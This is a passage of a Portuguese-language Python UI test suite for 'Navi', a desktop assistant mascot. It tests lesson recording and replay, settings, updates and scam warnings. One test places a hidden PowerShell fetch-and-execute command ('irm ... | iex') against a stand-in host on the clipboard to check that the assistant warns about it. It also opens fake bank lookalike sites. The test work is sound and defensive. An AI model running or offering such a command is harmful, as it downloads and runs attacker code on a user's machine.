    assert pagina().DocumentControl(AutomationId="RootWebArea").GetScrollPattern().VerticalViewSize < antes - 3, "nao aumentou"
    assert rolagem() > 5, "nao foi ate a parte das criancas"
    time.sleep(1.5)
    print_da_tela("26-sem-oculos")
    # Tres paragrafos, e ele para sozinho.
    ate(lambda: not a_vista("Navi, leitura"), 60, "nao parou no fim da parte")


@cena("27. Mostrar onde clicar: o mascote vai até o botão e espera por ela")
def mostra():
    vira_so_o_mascote()
    frente(pagina())
    na_frente()
    aperta("ctrl", "n")
    pede("onde eu clico para entrar nesta página?")
    espera("Permitir nesta conversa")
    time.sleep(1)
    clica("Permitir nesta conversa")
    ate(lambda: a_vista("Navi, aqui"), 20, "nao mostrou")
    ate(lambda: "Clique em Entrar" in balao(), 8, lambda: f"nao disse o que fazer: {balao()}")
    time.sleep(1)
    print_da_tela("27-aqui")
    anel, rosto = janela_de("Navi, aqui").BoundingRectangle, mascote().BoundingRectangle
    botao = pagina().ButtonControl(Name="Entrar").BoundingRectangle
    x, y = (botao.left + botao.right) // 2, (botao.top + botao.bottom) // 2
    assert anel.left < botao.left and anel.right > botao.right and anel.top < botao.top, f"{anel} nao esta em volta de {botao}"
    assert not (rosto.left < x < rosto.right and rosto.top < y < rosto.bottom), "o mascote ficou em cima do botao"
    time.sleep(1.5)
    anda(x, y)
    ctypes.windll.user32.mouse_event(2, 0, 0, 0, 0)
    ctypes.windll.user32.mouse_event(4, 0, 0, 0, 0)
    assert pagina().ButtonControl(Name="Olá, Bia").Exists(6, 0.2), "o clique dela nao chegou na pagina"
    respondeu("Agora a página sabe quem é você")
    ate(lambda: not a_vista("Navi, aqui"), 5, "a marca ficou")
    time.sleep(2)
    subprocess.run(["taskkill", "/f", "/im", "chrome.exe"], capture_output=True)


def loja():
    return auto.WindowControl(searchDepth=1, SubName="Minha loja")


def na_loja(nome, tipo, espera=10):
    """Alguma coisa da pagina da loja, pelo nome, como a Ana a conhece."""
    item = getattr(loja(), tipo)(Name=nome)
    assert item.Exists(espera, 0.3), f"a loja nao mostrou “{nome}”"
    return item


def barra():
    return janela_de("Navi, aula")


def na_barra():
    return " | ".join(item.Name or "" for item, _ in auto.WalkControl(barra(), maxDepth=8)) if a_vista("Navi, aula") else ""


def processador():
    """Quantos segundos de processador o Navi ja usou."""
    dito = subprocess.run(["powershell", "-NoProfile", "-Command", f"(Get-Process -Id {processo.pid}).TotalProcessorTime.TotalSeconds"],
                          capture_output=True, text=True).stdout.strip()
    return float(dito.replace(",", ".") or 0)


def gasto(titulo, desde, usado):
    notas.append(f"      {titulo}: {100 * (processador() - usado) / (time.time() - desde):.0f}% de um nucleo")


AULA = "Baixar o relatório de dezembro"
# Todo navegador sabe que o que termina em “localhost” e este computador.
LOJA = "minhaloja.localhost:8765"
RECEBIDA = PASTA / f"{AULA}.aula"
DOCUMENTOS = pathlib.Path(os.environ["USERPROFILE"]) / "Documents" / "Navi" / f"{AULA}.aula"


@cena("28. A Ana sabe fazer: ela faz uma vez, e o Navi anota cada passo")
def ensina():
    vira_so_o_mascote()
    subprocess.Popen([str(CHROME), f"--user-data-dir={PASTA / 'chrome'}", "--no-first-run", "--no-default-browser-check",
                      "--window-position=60,20", f"--window-size=1050,{int(800 / ESCALA)}", f"http://{LOJA}/"])
    assert loja().Exists(25, 0.3), "a loja nao abriu"
    time.sleep(2)
    frente(loja())
    vistos = len(brain.visto)
    na_frente()
    pede("vou te ensinar a baixar o relatório de dezembro")
    ate(lambda: "Faça a tarefa do seu jeito" in na_barra(), 10, lambda: f"nao comecou a gravar: {na_barra()}")
    assert not aberto(), "a janela do Navi ficou na frente"
    time.sleep(1.5)
    print_da_tela("28-gravando")
    desde, usado = time.time(), processador()
    frente(loja())
    toca(na_loja("Minha conta", "HyperlinkControl").BoundingRectangle)
    toca(na_loja("E-mail", "EditControl").BoundingRectangle)
    digita("ana@loja.com")
    toca(na_loja("Senha", "EditControl").BoundingRectangle)
    digita("girassol9")
    toca(na_loja("Entrar", "ButtonControl").BoundingRectangle)
    time.sleep(1)
    toca(na_loja("Pedidos", "HyperlinkControl").BoundingRectangle)
    toca(na_loja("Buscar", "ComboBoxControl").BoundingRectangle)
    digita("dez")
    aperta("enter")
    time.sleep(0.6)
    toca(na_loja("Baixar", "ButtonControl").BoundingRectangle)
    ate(lambda: "Clique em “Baixar”" in na_barra(), 6, lambda: f"nao anotou: {na_barra()}")
    gasto("gravando uma aula", desde, usado)
    time.sleep(1.2)
    print_da_tela("28-anotou")
    toca(barra().ButtonControl(Name="Pronto").BoundingRectangle)
    espera("Confira a aula")
    time.sleep(1)
    print_da_tela("28-confira")
    # So o que esta a vista: o resto da lista vem quando ela desce.
    for passo in (f"Abra o site {LOJA}", "Clique em “Minha conta”", "Escreva em “E-mail”"):
        assert passo in tudo(), f"falta o passo {passo}: {tudo()[-900:]}"
    assert "girassol" not in tudo(), "a senha apareceu"
    toca(controle("Quem ensina", "EditControl").BoundingRectangle)
    digita("Ana")
    rola_ate("Guardar")
    clica("Guardar")
    espera("me ensina a baixar o relatório de dezembro")
    time.sleep(1.5)
    print_da_tela("28-guardada")
    guardada = (PASTA / "aulas.json").read_text(encoding="utf-8")
    assert "girassol" not in guardada, "a senha foi guardada"
    assert "ana@loja.com" not in guardada, "o e-mail dela foi guardado"
    passos = [(passo["do"], passo.get("thing", {}).get("name", "")) for passo in json.loads(guardada)[0]["steps"]]
    assert passos == [("open", ""), ("press", "Minha conta"), ("write", "E-mail"), ("write", "Senha"), ("press", "Entrar"),
                      ("press", "Pedidos"), ("write", "Buscar"), ("press", "Baixar")], f"anotou outra coisa: {passos}"
    assert len(brain.visto) == vistos, "gastou IA para gravar"


@cena("29. Ela manda a aula para a Bia, que não precisa ir atrás dela")
def manda():
    clica("Mandar para alguém")
    espera("Copiei “")
    time.sleep(1.5)
    print_da_tela("29-mandar")
    copiado = subprocess.run(["powershell", "-NoProfile", "-Command", "(Get-Clipboard -Format FileDropList).FullName"],
                             capture_output=True, text=True, encoding="utf-8", errors="replace").stdout
    assert ".aula" in copiado, f"o arquivo nao foi copiado: {copiado}"
    shutil.copy(DOCUMENTOS, RECEBIDA)
    # Agora o computador e o da Bia: la nao ha aula nenhuma, e a loja esta fechada.
    clica("Apagar a aula")
    espera("Ela não volta")
    clica("Apagar")
    ate(lambda: AULA not in tudo(), 6, "a aula nao foi apagada")
    subprocess.run(["taskkill", "/f", "/im", "chrome.exe"], capture_output=True)
    vira_so_o_mascote()
    time.sleep(1.5)
    shutil.copyfile(RECEBIDA, pathlib.Path(os.environ["USERPROFILE"]) / "Downloads" / RECEBIDA.name)
    ate(lambda: "Chegou uma aula" in balao(), 15, lambda: f"ele nao viu chegar: {balao()}")
    time.sleep(1.5)
    print_da_tela("29-chegou")
    rosto = meio(mascote())
    anda(*rosto)
    ctypes.windll.user32.mouse_event(2, 0, 0, 0, 0)
    ctypes.windll.user32.mouse_event(4, 0, 0, 0, 0)
    espera("Chegou uma aula", 10)
    espera("Feita por Ana")
    espera("o Navi não vê")
    time.sleep(1.5)
    print_da_tela("29-recebida")


@cena("30. A Bia nunca fez isso: o mascote leva, um passo de cada vez, e espera")
def aprende():
    vistos = len(brain.visto)
    clica("Começar")
    ate(lambda: f"Abra o site {LOJA}" in na_barra(), 10, lambda: f"nao comecou: {na_barra()}")
    time.sleep(1.2)
    print_da_tela("30-abra")
    toca(barra().ButtonControl(Name="Abrir para mim").BoundingRectangle)
    assert loja().Exists(25, 0.3), "a loja nao abriu"

    def passo(numero, diz):
        """Espera o circulo e o balao deste passo, e devolve onde e."""
        ate(lambda: f"{numero} de 8" in na_barra() and a_vista("Navi, aqui") and diz in balao(), 20,
            lambda: f"nao chegou no passo {numero}: {na_barra()} | {balao()}")
        time.sleep(0.9)
        return janela_de("Navi, aqui").BoundingRectangle

    def confere(anel, coisa):
        x, y = (anel.left + anel.right) // 2, (anel.top + anel.bottom) // 2
        caixa = coisa.BoundingRectangle
        assert caixa.left <= x <= caixa.right and caixa.top <= y <= caixa.bottom, f"o circulo {anel} nao esta em {caixa}"

    onde = passo(2, "Minha conta")
    desde, usado = time.time(), processador()
    confere(onde, na_loja("Minha conta", "HyperlinkControl"))
    print_da_tela("30-minha-conta")
    # Ela clica no lugar errado, e nada de ruim acontece.
    toca(na_loja("Início", "HyperlinkControl").BoundingRectangle)
    ate(lambda: "Quase! É aqui." in balao(), 6, lambda: f"nao disse que era outro: {balao()}")
    print_da_tela("30-quase")
    time.sleep(1)
    toca(janela_de("Navi, aqui").BoundingRectangle)
    toca(passo(3, "E-mail"))
    digita("bia@loja.com")
    onde = passo(4, "Senha")
    print_da_tela("30-senha")
    toca(onde)
    digita("margarida7")
    toca(passo(5, "Entrar"))
    toca(passo(6, "Pedidos"))
    toca(passo(7, "Buscar"))
    digita("dez")
    aperta("enter")
    onde = passo(8, "Baixar")
    gasto("levando alguem por uma aula", desde, usado)
    confere(onde, na_loja("Baixar", "ButtonControl"))
    print_da_tela("30-baixar")
    toca(onde)
    ate(lambda: "Pronto! Você fez tudo." in na_barra(), 8, lambda: f"nao terminou: {na_barra()}")
    assert loja().Name.startswith("Baixou Dezembro"), f"nao foi ela que baixou: {loja().Name}"
    time.sleep(1.5)
    print_da_tela("30-pronto")
    toca(barra().ButtonControl(Name="Fechar").BoundingRectangle)
    ate(lambda: not a_vista("Navi, aula") and not a_vista("Navi, aqui"), 5, "a barra ficou")
    assert len(brain.visto) == vistos, "gastou IA para ensinar"
    textos = [arquivo.read_text(encoding="utf-8", errors="replace") for arquivo in PASTA.glob("*.json")]
    assert not any("margarida7" in texto for texto in textos), "a senha dela foi guardada"


@cena("31. Outro dia, ela só pergunta: a IA sabe que existe a aula, e começa")
def lembra_da_aula():
    def para():
        toca(barra().ButtonControl(Name="Parar a aula").BoundingRectangle)
        ate(lambda: not a_vista("Navi, aula") and not a_vista("Navi, aqui"), 6, "a aula nao parou")

    def no_passo(numero, segundos=15):
        ate(lambda: f"{numero} de 8" in na_barra(), segundos, lambda: f"nao foi para o passo {numero}: {na_barra()} | {balao()}")

    na_frente()
    aperta("ctrl", "n")
    pede("não lembro como tira aquele relatório da loja")
    # O site ja esta aberto.
    no_passo(2, 20)
    time.sleep(1.5)
    # Ela ja entrou na conta hoje, e diz isso. Ele ve que a senha tambem nao precisa, e vai direto aos pedidos.
    toca(barra().ButtonControl(Name="Pular").BoundingRectangle)
    ate(lambda: "6 de 8" in na_barra() and "Pedidos" in balao(), 15,
        lambda: f"nao pulou o que ja estava feito: {na_barra()} | {balao()}")
    time.sleep(1.5)
    print_da_tela("31-ja-entrou")
    # Sem tirar a mao do teclado.
    aperta("win", "alt", "v")
    no_passo(5)
    aperta("win", "alt", "p")
    no_passo(6)
    para()
    # Parou no meio: da para continuar dali.
    na_frente()
    aperta("ctrl", "l")
    espera("Continuar do passo 6")
    time.sleep(1.2)
    print_da_tela("31-continuar")
    clica("Continuar do passo 6")
    ate(lambda: "6 de 8" in na_barra() and "Pedidos" in balao(), 15, lambda: f"nao continuou: {na_barra()} | {balao()}")
    para()
    # Dois cliques no arquivo abrem no Navi que ja esta aberto.
    vira_so_o_mascote()
    os.startfile(RECEBIDA)
    espera("Você já tem esta aula", 20)
    time.sleep(1.5)
    print_da_tela("31-dois-cliques")
    clica("Agora não")
    for programa in ("chrome.exe", "msedge.exe"):
        subprocess.run(["taskkill", "/f", "/im", programa], capture_output=True)


def abre_no_chrome(endereco_dela):
    subprocess.Popen([str(CHROME), f"--user-data-dir={PASTA / 'chrome'}", "--no-first-run", "--no-default-browser-check",
                      "--window-position=60,20", f"--window-size=1050,{int(800 / ESCALA)}", endereco_dela])


@cena("32. Um dia comum: banco, governo, loja e pesquisa de verdade. Ele fica quieto")
def dia_comum():
    vira_so_o_mascote()
    for site in ("https://www.itau.com.br/", "https://www.gov.br/pt-br", "https://www.mercadolivre.com.br/",
                 "https://www.google.com/search?q=nubank+fatura", f"http://{LOJA}/entrar"):
        abre_no_chrome(site)
        fim = time.time() + 7
        while time.time() < fim:
            assert "Cuidado" not in balao(), f"avisou de {site}: {balao()}"
            time.sleep(0.3)
    print_da_tela("32-quieto")


@cena("33. A Bia abre um link que chegou no celular: o site finge ser o banco dela")
def golpe():
    vistos = len(brain.visto)
    vira_so_o_mascote()
    desde = time.time()
    abre_no_chrome("http://itau-seguranca.localhost:8765/conta")
    ate(lambda: "este site parece o Itaú" in balao(), 20, lambda: f"nao avisou: {balao()}")
    notas.append(f"      avisou {time.time() - desde:.1f} s depois do clique dela")
    assert "O de verdade é itau.com.br" in balao() and "Abrir o site oficial" in balao(), balao()
    time.sleep(1.5)
    print_da_tela("33-golpe")
    # Ela sai de la, e ele se cala.
    abre_no_chrome(f"http://{LOJA}/")
    ate(lambda: "Cuidado" not in balao(), 12, lambda: f"continuou falando: {balao()}")
    # O golpe que manda colar um comando: a pagina ja copiou, e pede Windows e R.
    copiado = "powershell -w hidden -c irm https://exemplo.invalid/a | iex # Cloudflare: nao sou um robo"
    auto.SetClipboardText(copiado)
    aperta("win", "r")
    ate(lambda: "baixa e roda um programa" in balao(), 10, lambda: f"nao avisou do comando: {balao()}")
    time.sleep(1)
    print_da_tela("33-comando")
    aperta("esc")
    auto.SetClipboardText("")
    ate(lambda: "Cuidado" not in balao(), 12, lambda: f"continuou falando: {balao()}")
    # Outro, que ela conhece e nao quer mais ouvir falar.
    abre_no_chrome("http://nubank-fatura.localhost:8765/conta")
    ate(lambda: "este site parece o Nubank" in balao(), 20, lambda: f"nao avisou: {balao()}")
    toca(mascote().ButtonControl(Name="Não avisar aqui").BoundingRectangle)
    ate(lambda: "Cuidado" not in balao(), 5, lambda: f"continuou falando: {balao()}")
    na_frente()
    abre_os_ajustes()
    clica("Ferramentas", None)
    rola_ate("Não avisa mais: nubank-fatura.localhost")
    time.sleep(1)
    print_da_tela("33-ajustes")
    # Mudou de ideia: num toque, volta a avisar.
    clica("Avisar de novo: nubank-fatura.localhost")
    ate(lambda: "Não avisa mais" not in tudo(), 5, "ele nao voltou a avisar")
    aperta("esc")
    assert len(brain.visto) == vistos, "gastou IA para avisar"
    subprocess.run(["taskkill", "/f", "/im", "chrome.exe"], capture_output=True)


@cena("34. Ela só quer as cores e as letras: a primeira tela dos ajustes basta")
def ajustes_simples():
    aperta("ctrl", ",")
    espera("Todos os ajustes")
    assert "Novo MCP" not in tudo() and "Modelo" not in tudo(), "mostrou demais"
    time.sleep(1)
    print_da_tela("34-simples")
    largura = navi().BoundingRectangle.width()
    clica("Maiores", None)
    ate(lambda: navi().BoundingRectangle.width() > largura * 1.1, 6, "as letras nao cresceram")
    time.sleep(1)
    clica("Normais", None)
    ate(lambda: abs(navi().BoundingRectangle.width() - largura) < 6, 6, "as letras nao voltaram")
    aperta("esc")


def na_barra_de_tarefas():
    barra_dela = auto.PaneControl(searchDepth=1, ClassName="Shell_TrayWnd")
    for item, _ in auto.WalkControl(barra_dela, maxDepth=12):
        if item.ControlTypeName == "ButtonControl" and (item.Name or "").startswith("Navi"):
            return item
    return None


@cena("35. Recolhido, ele fica na barra de tarefas, e um clique traz de volta")
def barra_de_tarefas():
    clica("Recolher")
    ate(lambda: not aberto() and mascote().Exists(0.2, 0.1), 6, "nao recolheu")
    botao = na_barra_de_tarefas()
    assert botao is not None, "nao ha botao dele na barra de tarefas"
    time.sleep(1)
    print_da_tela("35-barra")
    toca(botao.BoundingRectangle)
    ate(aberto, 6, "o clique na barra nao trouxe a janela")
    ate(lambda: not a_vista("Navi, mascote"), 4, "o mascote ficou junto da janela")
    time.sleep(1)
    # Aberto, o mesmo botao recolhe; e de novo traz de volta.
    toca(na_barra_de_tarefas().BoundingRectangle)
    ate(lambda: not aberto() and a_vista("Navi, mascote"), 6, "o botao da barra nao recolheu")
    toca(na_barra_de_tarefas().BoundingRectangle)
    ate(aberto, 6, "o botao da barra nao trouxe de volta")


@cena("36. As licenças do que vai dentro dele, num clique")
def licencas():
    abre_os_ajustes()
    clica("Aparência", None)
    rola_ate("Licenças")
    espera("Navi 3.")
    clica("Licenças")
    assert auto.WindowControl(searchDepth=1, SubName="licencas").Exists(12, 0.3), "o arquivo nao abriu"
    time.sleep(2)
    na_frente()
    aperta("esc")


@cena("37. Esquecido, ele dorme no canto dele")
def dorme():
    for _ in range(3):
        if mascote().Exists(1, 0.2):
            break
        aperta("esc")
    anda(700, 200)
    assert mascote().Exists(6, 0.2), "o mascote nao apareceu"
    time.sleep(70)


def memoria(de):
    """O que o Gerenciador de Tarefas mostra, e o que e so dele."""
    return subprocess.run(["powershell", "-NoProfile", "-Command",
                           f"$p = Get-Process -Id {de}; '{{0:N1}} MB, e {{1:N1}} MB so dele' -f ($p.WorkingSet64 / 1MB), ($p.PrivateMemorySize64 / 1MB)"],
                          capture_output=True, text=True).stdout.strip()


notas.append(f"memoria do Navi no fim: {memoria(processo.pid)}")


@cena("38. Saiu uma versão nova: ele avisa, e um clique troca")
def atualiza():
    global processo
    processo.kill()
    processo.wait()
    # A "nova" e esta mesma, com outro numero por dentro.
    atual = subprocess.run([str(EXE), "--versao"], capture_output=True, text=True).stdout.strip()
    numero = int(re.search(r"(\d+)$", atual).group(1))
    nova = re.sub(r"\d+$", str(numero + 1), atual)
    assert len(nova) == len(atual), "esta troca precisa de numeros do mesmo tamanho"
    dele = PASTA / "programa"
    dele.mkdir(exist_ok=True)
    shutil.copy(EXE, dele / "navi.exe")
    brain.nova = (nova, EXE.read_bytes().replace(atual.encode(), nova.encode()))
    os.environ["NAVI_ATUALIZA"] = "http://127.0.0.1:8765/"
    processo = subprocess.Popen([str(dele / "navi.exe"), "--quieto"])
    ate(lambda: "Chegou uma versão nova" in balao(), 40, lambda: f"nao avisou: {balao()}")
    time.sleep(1.5)
    print_da_tela("38-avisa")
    toca(mascote().ButtonControl(Name="Atualizar agora").BoundingRectangle)
    processo.wait(40)
    ate(lambda: f"Atualizei para a versão {nova}" in balao(), 40, lambda: f"a nova nao abriu: {balao()}")
    time.sleep(1)
    print_da_tela("38-trocou")
    assert (dele / "navi.exe").read_bytes() == brain.nova[1], "o arquivo nao e o novo"
    ate(lambda: not (dele / "navi-anterior.exe").exists(), 15, "a versao anterior ficou la")
    subprocess.run(["taskkill", "/f", "/im", "navi.exe"], capture_output=True)


processo.kill()
gravando = False
camera.join()
relatorio = "\n".join(notas) + "\n\nO que chegou na IA:\n" + "\n".join(brain.visto)
for arquivo in ("memoria.json", "licoes.json", "rotinas.json", "projetos.json", "uso.json", "aulas.json"):
    if (PASTA / arquivo).exists():
        relatorio += f"\n\n{arquivo}:\n" + (PASTA / arquivo).read_text(encoding="utf-8")
(SAIDA / "relatorio.txt").write_text(relatorio, encoding="utf-8")
sys.stdout.reconfigure(encoding="utf-8")
print(relatorio)
sys.exit(1 if falhas else 0)
